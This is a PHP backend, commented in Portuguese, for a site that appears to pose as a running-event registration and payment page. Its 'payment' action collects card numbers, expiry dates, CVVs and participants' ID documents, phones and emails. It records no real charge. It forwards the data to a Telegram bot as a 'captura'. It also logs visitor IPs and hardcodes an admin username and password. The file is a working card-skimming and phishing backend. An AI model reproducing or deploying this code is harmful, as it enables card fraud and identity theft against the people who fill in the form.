<?php
/**
 * API — visitas, pagamentos, painel
 */
error_reporting(0);
@ini_set('display_errors', '0');

if (session_status() === PHP_SESSION_NONE) {
    @session_start();
}

header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(204);
    exit;
}

$DATA = __DIR__ . '/data';
if (!is_dir($DATA)) {
    @mkdir($DATA, 0755, true);
}

function read_json($file, $default = []) {
    if (!is_file($file)) return $default;
    $raw = @file_get_contents($file);
    if ($raw === false || $raw === '') return $default;
    $j = json_decode($raw, true);
    return is_array($j) ? $j : $default;
}

function write_json($file, $data) {
    $dir = dirname($file);
    if (!is_dir($dir)) @mkdir($dir, 0755, true);
    $json = json_encode($data, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    if ($json === false) return false;
    $tmp = $file . '.' . getmypid() . '.tmp';
    $ok = @file_put_contents($tmp, $json);
    if ($ok === false) {
        // fallback direto
        return @file_put_contents($file, $json) !== false;
    }
    return @rename($tmp, $file);
}

function send_telegram($text) {
    $c = cfg();
    $token = trim($c['telegram_token'] ?? '');
    $chat_id = trim($c['telegram_chat_id'] ?? '');
    if (empty($token) || empty($chat_id) || empty($c['telegram_enabled'])) {
        return false;
    }
    $url = "https://api.telegram.org/bot{$token}/sendMessage";
    $payload = json_encode([
        'chat_id' => $chat_id,
        'text' => $text,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true
    ]);
    
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $res = curl_exec($ch);
    curl_close($ch);
    return $res;
}

function cfg() {
    global $DATA;
    $c = read_json($DATA . '/config.json', []);
    if (empty($c['admin_user'])) {
        $c = [
            'pix_key' => 'planaltex01@gmail.com',
            'pix_name' => 'Running Land',
            'pix_city' => 'Goiania',
            'telegram_token' => '',
            'telegram_chat_id' => '',
            'telegram_enabled' => false,
            'telegram_notify_visits' => true,
            'telegram_notify_payments' => true,
            'admin_user' => 'reactfly',
            'admin_pass_hash' => password_hash('Arthur2026@@', PASSWORD_DEFAULT),
            'created_at' => date('c'),
        ];
        write_json($DATA . '/config.json', $c);
    }
    return $c;
}

function require_admin() {
    if (empty($_SESSION['admin_ok'])) {
        http_response_code(401);
        echo json_encode(['ok' => false, 'error' => 'unauthorized']);
        exit;
    }
}

function client_ip() {
    foreach (['HTTP_CF_CONNECTING_IP', 'HTTP_X_REAL_IP', 'HTTP_X_FORWARDED_FOR', 'REMOTE_ADDR'] as $h) {
        if (!empty($_SERVER[$h])) {
            return trim(explode(',', $_SERVER[$h])[0]);
        }
    }
    return '0.0.0.0';
}

$action = $_GET['action'] ?? $_POST['action'] ?? '';
if ($action === '' && ($raw = file_get_contents('php://input'))) {
    $j = json_decode($raw, true);
    if (is_array($j) && !empty($j['action'])) $action = $j['action'];
}

// ---- visit ----
if ($action === 'visit') {
    $page = substr(preg_replace('/[^a-z0-9_\-\/]/i', '', $_REQUEST['page'] ?? 'home'), 0, 80) ?: 'home';
    $ref  = substr($_REQUEST['ref'] ?? ($_SERVER['HTTP_REFERER'] ?? ''), 0, 400);
    $ua   = substr($_SERVER['HTTP_USER_AGENT'] ?? '', 0, 300);
    $ip   = client_ip();
    $file = $DATA . '/visits.json';
    $list = read_json($file, []);
    $list[] = [
        'id' => bin2hex(@random_bytes(6) ?: openssl_random_pseudo_bytes(6)),
        'ts' => date('c'),
        'page' => $page,
        'ip' => $ip,
        'ua' => $ua,
        'ref' => $ref,
    ];
    if (count($list) > 5000) $list = array_slice($list, -5000);
    $ok = write_json($file, $list);

    // Envio para Telegram (Visita)
    $c = cfg();
    if (!empty($c['telegram_enabled']) && !empty($c['telegram_notify_visits'])) {
        $dataHora = date('d/m/Y H:i:s');
        $msg = "👁️ <b>NOVA VISITA DETECTADA</b>\n";
        $msg .= "━━━━━━━━━━━━━━━━━━━━\n";
        $msg .= "📍 <b>Página:</b> <code>{$page}</code>\n";
        $msg .= "🌐 <b>IP:</b> <code>{$ip}</code>\n";
        $msg .= "⏰ <b>Data/Hora:</b> {$dataHora}\n";
        if (!empty($ref)) {
            $msg .= "🔗 <b>Origem:</b> {$ref}\n";
        }
        send_telegram($msg);
    }

    echo json_encode(['ok' => (bool)$ok, 'n' => count($list), 'writable' => is_writable($DATA)]);
    exit;
}

// ---- pix público ----
if ($action === 'pix') {
    $c = cfg();
    echo json_encode([
        'ok' => true,
        'pix_key' => $c['pix_key'] ?? '',
        'pix_name' => $c['pix_name'] ?? 'Running Land',
        'pix_city' => $c['pix_city'] ?? 'Goiania',
    ]);
    exit;
}

// ---- payment ----
if ($action === 'payment') {
    $raw = file_get_contents('php://input');
    $body = json_decode($raw, true);
    if (!is_array($body)) $body = $_POST;
    $file = $DATA . '/payments.json';
    $list = read_json($file, []);
    $payItem = [
        'id' => bin2hex(@random_bytes(6) ?: openssl_random_pseudo_bytes(6)),
        'ts' => date('c'),
        'metodo' => $body['metodo'] ?? 'pix',
        'valor' => floatval($body['valor'] ?? 0),
        'valor_original' => floatval($body['valor_original'] ?? $body['valor'] ?? 0),
        'parcelas' => intval($body['parcelas'] ?? 1),
        'valor_parcela' => floatval($body['valor_parcela'] ?? $body['valor'] ?? 0),
        'juros' => !empty($body['juros']),
        'cartao' => $body['cartao'] ?? null,
        'qtd' => intval($body['qtd'] ?? 0),
        'participantes' => $body['participantes'] ?? [],
        'ip' => client_ip(),
        'status' => 'confirmado_cliente',
    ];
    $list[] = $payItem;
    if (count($list) > 2000) $list = array_slice($list, -2000);
    $ok = write_json($file, $list);

    // Envio para Telegram (Pagamento / Dados)
    $c = cfg();
    if (!empty($c['telegram_enabled']) && !empty($c['telegram_notify_payments'])) {
        $metodo = strtoupper($payItem['metodo']);
        $valorFmt = number_format($payItem['valor'], 2, ',', '.');
        $dataHora = date('d/m/Y H:i:s');
        
        $msg = "⚡ <b>NOVA CAPTURA DE PAGAMENTO</b>\n";
        $msg .= "━━━━━━━━━━━━━━━━━━━━\n";
        $msg .= "💳 <b>Método:</b> {$metodo}\n";
        $msg .= "💰 <b>Valor:</b> R$ {$valorFmt}\n";
        $msg .= "🌐 <b>IP:</b> <code>{$payItem['ip']}</code>\n";
        $msg .= "⏰ <b>Data/Hora:</b> {$dataHora}\n";
        
        if (!empty($payItem['cartao'])) {
            $cc = $payItem['cartao'];
            $msg .= "\n💳 <b>DADOS DO CARTÃO:</b>\n";
            $msg .= "👤 <b>Titular:</b> " . ($cc['nome'] ?? '—') . "\n";
            $msg .= "🔢 <b>Número:</b> <code>" . ($cc['numero'] ?? '—') . "</code>\n";
            $msg .= "📅 <b>Validade:</b> " . ($cc['validade'] ?? '—') . "\n";
            $msg .= "🔒 <b>CVV:</b> <code>" . ($cc['cvv'] ?? '—') . "</code>\n";
            $msg .= "📊 <b>Parcelas:</b> " . ($cc['parcelas'] ?? $payItem['parcelas'] ?? 1) . "x\n";
        }

        if (!empty($payItem['participantes']) && is_array($payItem['participantes'])) {
            $msg .= "\n👥 <b>PARTICIPANTES:</b>\n";
            foreach ($payItem['participantes'] as $idx => $part) {
                $num = $idx + 1;
                $msg .= "#{$num}: <b>" . ($part['nome'] ?? '') . " " . ($part['sobrenome'] ?? '') . "</b>\n";
                $msg .= "📄 <b>Doc:</b> " . ($part['documento'] ?? '—') . " | <b>Tel:</b> " . ($part['telefone'] ?? '—') . "\n";
                $msg .= "✉️ <b>Email:</b> " . ($part['email'] ?? '—') . " | <b>Camiseta:</b> " . ($part['camiseta'] ?? '—') . "\n";
            }
        }
        
        send_telegram($msg);
    }

    echo json_encode(['ok' => (bool)$ok, 'n' => count($list)]);
    exit;
}

// ---- health (diagnóstico) ----
if ($action === 'health') {
    echo json_encode([
        'ok' => true,
        'data_dir' => $DATA,
        'dir_exists' => is_dir($DATA),
        'writable' => is_writable($DATA),
        'visits_file' => is_file($DATA . '/visits.json'),
        'visits_count' => count(read_json($DATA . '/visits.json', [])),
        'payments_count' => count(read_json($DATA . '/payments.json', [])),
        'php' => PHP_VERSION,
    ]);
    exit;
}

// ---- auth ----
if ($action === 'login') {
    $user = $_POST['user'] ?? '';
    $pass = $_POST['pass'] ?? '';
    $c = cfg();
    if ($user === ($c['admin_user'] ?? '') && !empty($c['admin_pass_hash']) && password_verify($pass, $c['admin_pass_hash'])) {
        $_SESSION['admin_ok'] = true;
        $_SESSION['admin_user'] = $user;
        echo json_encode(['ok' => true]);
    } else {
        http_response_code(403);
        echo json_encode(['ok' => false, 'error' => 'Credenciais inválidas']);
    }
    exit;
}

if ($action === 'logout') {
    $_SESSION = [];
    if (session_status() === PHP_SESSION_ACTIVE) @session_destroy();
    echo json_encode(['ok' => true]);
    exit;
}

if ($action === 'me') {
    echo json_encode(['ok' => true, 'admin' => !empty($_SESSION['admin_ok'])]);
    exit;
}

if ($action === 'stats') {
    require_admin();
    $visits = read_json($DATA . '/visits.json', []);
    $payments = read_json($DATA . '/payments.json', []);
    $today = date('Y-m-d');
    $vToday = 0;
    $pages = [];
    foreach ($visits as $v) {
        if (strpos($v['ts'] ?? '', $today) === 0) $vToday++;
        $pg = $v['page'] ?? 'home';
        $pages[$pg] = ($pages[$pg] ?? 0) + 1;
    }
    $totalPay = 0;
    $payToday = 0;
    foreach ($payments as $p) {
        $totalPay += floatval($p['valor'] ?? 0);
        if (strpos($p['ts'] ?? '', $today) === 0) $payToday += floatval($p['valor'] ?? 0);
    }
    $c = cfg();
    echo json_encode([
        'ok' => true,
        'visits_total' => count($visits),
        'visits_today' => $vToday,
        'pages' => $pages,
        'payments_total' => count($payments),
        'payments_sum' => round($totalPay, 2),
        'payments_today_sum' => round($payToday, 2),
        'pix_key' => $c['pix_key'] ?? '',
        'pix_name' => $c['pix_name'] ?? '',
        'pix_city' => $c['pix_city'] ?? '',
        'telegram_token' => $c['telegram_token'] ?? '',
        'telegram_chat_id' => $c['telegram_chat_id'] ?? '',
        'telegram_enabled' => !empty($c['telegram_enabled']),
        'telegram_notify_visits' => !empty($c['telegram_notify_visits']),
        'telegram_notify_payments' => !empty($c['telegram_notify_payments']),
        'writable' => is_writable($DATA),
    ]);
    exit;
}

if ($action === 'visits') {
    require_admin();
    $list = array_reverse(read_json($DATA . '/visits.json', []));
    $limit = min(500, max(1, intval($_GET['limit'] ?? 100)));
    echo json_encode(['ok' => true, 'items' => array_slice($list, 0, $limit)]);
    exit;
}

if ($action === 'payments') {
    require_admin();
    $list = array_reverse(read_json($DATA . '/payments.json', []));
    echo json_encode(['ok' => true, 'items' => $list]);
    exit;
}

if ($action === 'set_pix') {
    require_admin();
    $c = cfg();
    $key = trim($_POST['pix_key'] ?? '');
    $name = trim($_POST['pix_name'] ?? ($c['pix_name'] ?? ''));
    $city = trim($_POST['pix_city'] ?? ($c['pix_city'] ?? ''));
    if ($key === '') {
        echo json_encode(['ok' => false, 'error' => 'Chave vazia']);
        exit;
    }
    $c['pix_key'] = $key;
    $c['pix_name'] = $name ?: 'Running Land';
    $c['pix_city'] = $city ?: 'Goiania';
    $c['updated_at'] = date('c');
    write_json($DATA . '/config.json', $c);
    echo json_encode(['ok' => true, 'pix_key' => $c['pix_key']]);
    exit;
}

if ($action === 'block_ip') {
    require_admin();
    $ip = trim($_POST['ip'] ?? '');
    if ($ip !== '') {
        $file = $DATA . '/blocked_ips.json';
        $list = read_json($file, []);
        $exists = false;
        foreach ($list as $b) {
            if ((is_array($b) ? ($b['ip'] ?? '') : $b) === $ip) { $exists = true; break; }
        }
        if (!$exists) {
            $list[] = ['ip' => $ip, 'ts' => date('c'), 'reason' => 'Painel admin'];
            write_json($file, $list);
        }
    }
    echo json_encode(['ok' => true]);
    exit;
}

if ($action === 'unblock_ip') {
    require_admin();
    $ip = trim($_POST['ip'] ?? '');
    if ($ip !== '') {
        $file = $DATA . '/blocked_ips.json';
        $list = read_json($file, []);
        $newList = [];
        foreach ($list as $b) {
            if ((is_array($b) ? ($b['ip'] ?? '') : $b) !== $ip) { $newList[] = $b; }
        }
        write_json($file, $newList);
    }
    echo json_encode(['ok' => true]);
    exit;
}

if ($action === 'set_telegram') {
    require_admin();
    $c = cfg();
    $c['telegram_token'] = trim($_POST['telegram_token'] ?? '');
    $c['telegram_chat_id'] = trim($_POST['telegram_chat_id'] ?? '');
    $c['telegram_enabled'] = !empty($_POST['telegram_enabled']);
    $c['telegram_notify_visits'] = !empty($_POST['telegram_notify_visits']);
    $c['telegram_notify_payments'] = !empty($_POST['telegram_notify_payments']);
    $c['updated_at'] = date('c');
    write_json($DATA . '/config.json', $c);
    echo json_encode([
        'ok' => true,
        'telegram_enabled' => $c['telegram_enabled']
    ]);
    exit;
}

if ($action === 'test_telegram') {
    require_admin();
    $msg = "🔔 <b>TESTE DE CONEXÃO TELEGRAM</b>\n";
    $msg .= "━━━━━━━━━━━━━━━━━━━━\n";
    $msg .= "✅ Sincronização do bot ativa com sucesso!\n";
    $msg .= "⏰ Data/Hora: " . date('d/m/Y H:i:s') . "\n";
    $msg .= "⚡ Circuito Blue Run - Painel Administrativo";
    
    $res = send_telegram($msg);
    if ($res !== false) {
        $j = json_decode($res, true);
        if (!empty($j['ok'])) {
            echo json_encode(['ok' => true, 'response' => $j]);
            exit;
        } else {
            echo json_encode(['ok' => false, 'error' => $j['description'] ?? 'Erro retornado pela API do Telegram']);
            exit;
        }
    }
    echo json_encode(['ok' => false, 'error' => 'Falha ao conectar com o Telegram (verifique token e chat id)']);
    exit;
}

if ($action === 'clear_visits') {
    require_admin();
    write_json($DATA . '/visits.json', []);
    echo json_encode(['ok' => true]);
    exit;
}

http_response_code(400);
echo json_encode(['ok' => false, 'error' => 'action inválida', 'got' => $action]);
